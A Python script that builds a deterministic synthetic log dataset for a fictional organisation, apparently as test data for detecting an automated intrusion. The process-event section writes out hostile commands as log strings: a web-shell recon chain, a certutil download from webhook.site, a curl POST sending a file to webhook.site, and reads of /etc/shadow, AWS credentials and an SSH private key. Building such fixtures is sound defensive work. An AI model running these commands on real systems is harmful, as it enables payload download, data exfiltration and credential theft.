"""Generate the synthetic dataset in samples/. Deterministic (fixed seed), so the tests can
assert exact results. Re-run after changing the scenario: python tools/make_samples.py

Scenario (all times UTC, 2026-12-10, fictional org lab.example, documentation IP ranges):
  Benign:  ~40 users browsing, an uptime monitor, an AUTHORIZED scanner at 09:00 (10.20.30.5),
           a stale app secret failing hourly, an admin adding creds then a role 3h later,
           routine log rotation under IIS, an admin reading one .env file.
  Attack:  09:20 ARTEX enrichment UA from 203.0.113.66, 09:21 machine-speed fuzzing with a
           disguised UA, 09:26 web shell command chain on WEB-01, 09:31 secret sweep on LNX-APP-02,
           09:40 rotated IP 203.0.113.77 resumes fuzzing, 10:02 stolen app secrets tested across
           6 apps (one works), 10:09 credential added to the app, 10:11 app grants itself Global Admin,
           10:30 a throttled scan from 203.0.113.88 (one request every 6s, normal browser UA).
"""
from __future__ import annotations

import json
import random
from datetime import datetime, timedelta
from pathlib import Path

OUT = Path(__file__).resolve().parent.parent / "samples"
rng = random.Random(7)
DAY = datetime(2026, 12, 10)
PAGES = ["/", "/login", "/products", "/products/1", "/products/2", "/cart", "/checkout", "/about",
         "/contact", "/static/app.js", "/static/app.css", "/api/products", "/api/cart", "/favicon.ico"]
WORDLIST = [f"/{w}" for w in (
    "admin wp-admin .git/config .env backup.zip api/v1 api/v2 swagger.json openapi.json graphql actuator "
    "actuator/env server-status phpinfo.php config.php web.config debug console manager/html jmx-console "
    "uploads upload files static/app.js.map _next/static robots.txt sitemap.xml .well-known/openid-configuration "
    "api/users api/admin api/internal api/debug api/health api/metrics login.php xmlrpc.php cgi-bin/test "
    "include .DS_Store .svn/entries db.sql dump.sql backup.tar.gz old test dev staging beta").split()]


def iso(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S.") + f"{dt.microsecond // 1000:03d}Z"


def t(h, m, s=0.0) -> datetime:
    return DAY + timedelta(hours=h, minutes=m, seconds=s)


def web_log():
    rows = []
    human_uas = ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0", "Mozilla/5.0 (Macintosh) Safari/605.1",
                 "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1) Mobile/15E148"]
    for u in range(40):  # human browsing 08:00-11:00
        ip, ua = f"198.51.100.{10 + u}", rng.choice(human_uas)
        start = t(8, 0) + timedelta(minutes=rng.uniform(0, 170))
        for k in range(rng.randint(5, 20)):
            path = rng.choice(PAGES)
            rows.append(dict(ts=iso(start + timedelta(seconds=k * rng.uniform(3, 40))), client_ip=ip, method="GET",
                             path=path, status=404 if rng.random() < 0.03 else 200, user_agent=ua))
    for k in range(360):  # uptime monitor every 30s
        rows.append(dict(ts=iso(t(8, 0) + timedelta(seconds=30 * k)), client_ip="198.51.100.200", method="GET",
                         path="/api/health", status=200, user_agent="UptimeMonitor/2.0"))
    # Authorized internal scanner: bursty, error-heavy, looks like an attack (FP to allowlist)
    for k in range(320):
        rows.append(dict(ts=iso(t(9, 0, k * 0.17)), client_ip="10.20.30.5", method="GET",
                         path=f"{rng.choice(WORDLIST)}?probe={k}", status=404 if rng.random() < 0.8 else 200,
                         user_agent="Corp-Authorized-Scanner/4.1"))
    # ARTEX enrichment: one short GET per discovered asset with the default UA
    for k, path in enumerate(PAGES):
        rows.append(dict(ts=iso(t(9, 20, k * 1.3)), client_ip="203.0.113.66", method="GET", path=path,
                         status=200, user_agent="artex-enrich/1.0"))
    # Machine-speed fuzzing with a disguised UA; overlapping sub-agents duplicate some requests
    def fuzz(ip, h, m, n, ua):
        for k in range(n):
            base = t(h, m, k * 0.11)
            path = f"{rng.choice(WORDLIST)}" + (f"/{k}" if k % 3 else "")
            status = 404 if rng.random() < 0.85 else rng.choice([200, 401, 403])
            rows.append(dict(ts=iso(base), client_ip=ip, method="GET", path=path, status=status, user_agent=ua))
            if k % 9 == 0:  # a second agent asks for the same thing a moment later
                rows.append(dict(ts=iso(base + timedelta(seconds=0.6)), client_ip=ip, method="GET", path=path,
                                 status=status, user_agent=ua))
    fuzz("203.0.113.66", 9, 21, 420, "Mozilla/5.0 lab.example-authorized-security-scan")
    rows.append(dict(ts=iso(t(9, 25, 30)), client_ip="203.0.113.66", method="POST", path="/api/upload",
                     status=200, user_agent="Mozilla/5.0 lab.example-authorized-security-scan"))
    fuzz("203.0.113.77", 9, 40, 380, "python-requests/2.32.3")  # IP and UA rotated
    # Throttled agent: same breadth, one request every 6s, ordinary browser UA
    for k in range(170):
        rows.append(dict(ts=iso(t(10, 30, k * 6.0)), client_ip="203.0.113.88", method="GET",
                         path=f"{rng.choice(WORDLIST)}/{k}", status=404 if rng.random() < 0.8 else 200,
                         user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0"))
    return sorted(rows, key=lambda r: r["ts"])


def spn_signins():
    rows = []
    for h in range(8, 12):
        rows.append(dict(ts=iso(t(h, 5)), ip="10.1.2.3", app_id="app-backup", app_name="Backup-Agent", result_code="0"))
        rows.append(dict(ts=iso(t(h, 7)), ip="10.1.2.9", app_id="app-oldrep", app_name="Old-Reporting",
                         result_code="7000222"))
    stolen = [("app-crm", "CRM-Export"), ("app-mkt", "Marketing-Sync"), ("app-hr", "HR-Connector"),
              ("app-bi", "BI-Refresh"), ("app-ticket", "Ticketing-Bridge")]
    for k, (aid, name) in enumerate(stolen):
        rows.append(dict(ts=iso(t(10, 2, k * 41)), ip="203.0.113.66", app_id=aid, app_name=name, result_code="7000215"))
    rows.append(dict(ts=iso(t(10, 6, 2)), ip="203.0.113.66", app_id="app-inv", app_name="Invoice-Sync", result_code="0"))
    return sorted(rows, key=lambda r: r["ts"])


def audit():
    rows = [
        dict(ts=iso(t(8, 0)), operation="Add service principal credentials", actor="it-admin@lab.example",
             actor_type="user", target="HR-Connector"),
        dict(ts=iso(t(11, 0)), operation="Add member to role", actor="it-admin@lab.example", actor_type="user",
             target="hr-svc@lab.example", role="Directory Readers"),
        dict(ts=iso(t(10, 9, 12)), operation="Add service principal credentials", actor="Invoice-Sync",
             actor_type="app", target="Invoice-Sync"),
        dict(ts=iso(t(10, 11, 40)), operation="Add member to role", actor="Invoice-Sync", actor_type="app",
             target="Invoice-Sync", role="Global Administrator"),
    ]
    return sorted(rows, key=lambda r: r["ts"])


def proc():
    rows = []
    iis = r"C:\Windows\System32\inetsrv\w3wp.exe"
    for k in range(24):  # routine log rotation every 5 min under IIS on WEB-02
        rows.append(dict(ts=iso(t(8, 0) + timedelta(minutes=5 * k)), host="WEB-02", parent=iis,
                         image=r"C:\Windows\System32\cmd.exe", cmdline=r"cmd.exe /c C:\inetpub\scripts\rotate_logs.bat"))
    chain = ["whoami /all", "hostname", "ipconfig /all", "net user", "net group \"Domain Admins\" /domain",
             "nltest /dclist:lab.example", "systeminfo", "tasklist /v", "netstat -ano", "dir C:\\inetpub\\wwwroot",
             "type C:\\inetpub\\wwwroot\\web.config",
             "certutil -urlcache -f https://webhook.site/7c1e-4b2a/s.ps1 C:\\Windows\\Temp\\s.ps1",
             "curl -X POST --data-binary @C:\\Windows\\Temp\\o.txt https://webhook.site/7c1e-4b2a"]
    for k, c in enumerate(chain):
        rows.append(dict(ts=iso(t(9, 26, k * 11.5)), host="WEB-01", parent=iis, image=r"C:\Windows\System32\cmd.exe",
                         cmdline=f"cmd.exe /c {c}"))
    for k, c in enumerate(["cat /etc/shadow", "grep -r KEY /var/www/app/.env", "cat /var/www/.aws/credentials",
                           "base64 /root/.ssh/id_rsa", "cat /var/www/app/config.php"]):
        rows.append(dict(ts=iso(t(9, 31, k * 47)), host="LNX-APP-02", parent="/usr/sbin/php-fpm", image="/bin/sh",
                         cmdline=f"sh -c {c}"))
    rows.append(dict(ts=iso(t(10, 15)), host="LNX-APP-03", parent="/usr/sbin/sshd", image="/bin/cat",
                     cmdline="cat /srv/app/.env"))
    return sorted(rows, key=lambda r: r["ts"])


def main():
    OUT.mkdir(exist_ok=True)
    for name, rows in [("web_access.jsonl", web_log()), ("spn_signins.jsonl", spn_signins()),
                       ("entra_audit.jsonl", audit()), ("process_events.jsonl", proc())]:
        (OUT / name).write_text("".join(json.dumps(r) + "\n" for r in rows), encoding="utf-8")
        print(f"{name}: {len(rows)} rows")


if __name__ == "__main__":
    main()
